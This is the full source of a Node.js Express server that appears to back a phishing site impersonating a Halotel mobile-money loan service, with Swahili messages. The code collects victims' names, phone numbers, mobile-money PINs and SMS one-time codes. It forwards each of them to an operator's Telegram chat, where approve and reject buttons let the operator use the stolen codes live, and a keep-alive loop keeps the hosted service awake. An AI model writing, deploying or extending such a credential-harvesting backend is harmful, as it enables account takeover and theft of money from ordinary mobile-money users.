require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const axios = require('axios'); 
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

// ---------- KEEP ALIVE ENDPOINT ----------
app.get('/api/ping', (req, res) => {
  res.status(200).send('Awake');
});

// ---------- SESSION ----------
app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

// ---------- STEP 1: LOAN DETAILS ----------
app.post('/api/submit-page4', wrap(async (req, res) => {
  const { sessionId, data } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page4: data, status: 'pending_4' });

  // SWAHILI TELEGRAM MESSAGE
  const msg =
    `­¤ōØ *HALOTEL MAOMBI YA MKOPO — HATUA 1*\n\n` +
    `*Jina:* ${esc(data.fullName)}\n` +
    `*Umri:* ${esc(data.income)}\n` +
    `*Simu:* ${esc(data.loanTerm)}\n` +
    `*Kiasi Kilichoombwa:* ${esc(data.loanAmount)}\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Kubali Taarifa', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Kataa',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  res.json({ success: true });
}));

// ---------- STEP 2: PHONE & PIN ----------
app.post('/api/submit-page5-6', wrap(async (req, res) => {
  const { sessionId, page5, page6 } = req.body;
  
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page5, page6, status: 'pending_pin' });

  let p4Name = "Unknown";
  let p4Amount = "Unknown";
  if (session.page4) {
    try { 
      const parsed = JSON.parse(session.page4);
      p4Name = parsed.fullName; 
      p4Amount = parsed.loanAmount;
    } catch(e){}
  }
  
  // SWAHILI TELEGRAM MESSAGE
  const msg =
    `­¤öÉ *HALOTEL KUINGIA KWA USALAMA — HATUA 2*\n\n` +
    `*Jina:* ${esc(p4Name)}\n` +
    `*Kiasi cha Mkopo:* ${esc(p4Amount)}\n\n` +
    `*— TAARIFA ZA KUINGIA —*\n` +
    `Simu: ${esc(page5.q1)}\n` +
    `PIN: \`${esc(page5.q2)}\`\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Kubali PIN', callback_data: `approve_pin:${sessionId}` }],
        [{ text: '❌ Kataa PIN', callback_data: `reject_pin:${sessionId}` }]
      ]
    }
  });
  res.json({ success: true });
}));

// ---------- STEP 3: SMS / OTP ----------
app.post('/api/verify-code', wrap(async (req, res) => {
  const { sessionId, code } = req.body;
  const session = await db.getSession(sessionId);
  
  if (!session) return res.status(404).json({ error: 'Session not found' });

  await db.updateSession(sessionId, { status: 'pending_sms', verification_code: code });

  let p4Name = "Unknown";
  let p5Phone = "Unknown";
  if (session.page4) { try { p4Name = JSON.parse(session.page4).fullName; } catch(e){} }
  if (session.page5) { try { p5Phone = JSON.parse(session.page5).q1; } catch(e){} }

  // SWAHILI TELEGRAM MESSAGE
  const msg = `­¤ō▒ *HALOTEL SMS IMETUMWA — HATUA YA MWISHO*\n\n` +
              `*Jina:* ${esc(p4Name)}\n` +
              `*Simu:* ${esc(p5Phone)}\n\n` +
              `*— UJUMBE WA SMS —*\n` +
              `\`\`\`\n${esc(code)}\n\`\`\`\n\n` +
              `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Kubali SMS (Toa Mkopo)', callback_data: `approve_sms:${sessionId}` }],
        [{ text: '❌ Kataa SMS', callback_data: `reject_sms:${sessionId}` }]
      ]
    }
  });

  res.json({ success: true, message: 'Inasubiri idhini ya msimamizi' });
}));

// ---------- STATUS CHECK ----------
app.get('/api/status/:sessionId', wrap(async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Not found or expired' });
  res.json({ status: session.status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    const session = await db.getSession(sessionId);
    if (!session) {
      return bot.answerCallbackQuery(query.id, { text: 'Muda wa kikao umeisha.' });
    }

    // SWAHILI STATUS LABELS
    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ TAARIFA ZIMEKUBALIWA' },
      reject_4:    { status: 'rejected_4',   label: '❌ TAARIFA ZIMEKATALIWA' },
      approve_pin: { status: 'approved_pin', label: '✅ PIN IMEKUBALIWA' },
      reject_pin:  { status: 'rejected_pin', label: '❌ PIN IMEKATALIWA' },
      approve_sms: { status: 'completed',    label: '✅ SMS IMEKUBALIWA — MKOPO UMETOLEWA' },
      reject_sms:  { status: 'rejected_sms', label: '❌ SMS IMEKATALIWA' }
    };
    
    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Kitendo kisichojulikana.' });

    await db.updateSession(sessionId, { status: action.status });

    const originalText = query.message.text;
    
    await bot.editMessageText(`${originalText}\n\n————————————\n*HALI:* ${action.label}`, {
      chat_id: chatId, 
      message_id: msgId, 
      parse_mode: 'Markdown',
      reply_markup: { inline_keyboard: [] }
    });
    
    bot.answerCallbackQuery(query.id, { text: 'Hali imesasishwa!' });
  } catch (err) {
    console.error('callback error:', err.message);
    try { bot.answerCallbackQuery(query.id, { text: 'Hitilafu.' }); } catch {}
  }
});

// ---------- KEEP ALIVE (PREVENT RENDER SLEEP) ----------
const APP_URL = process.env.RENDER_EXTERNAL_URL || 'https://your-halotel-app.onrender.com';

setInterval(async () => {
  try {
    await axios.get(`${APP_URL}/api/ping`);
    console.log(`[Keep-Alive] Successfully pinged ${APP_URL}`);
  } catch (error) {
    console.error(`[Keep-Alive] Failed to ping: ${error.message}`);
  }
}, 14 * 60 * 1000); 

// ---------- START SERVER ----------
const PORT = process.env.PORT || 3000;

db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server on port ${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });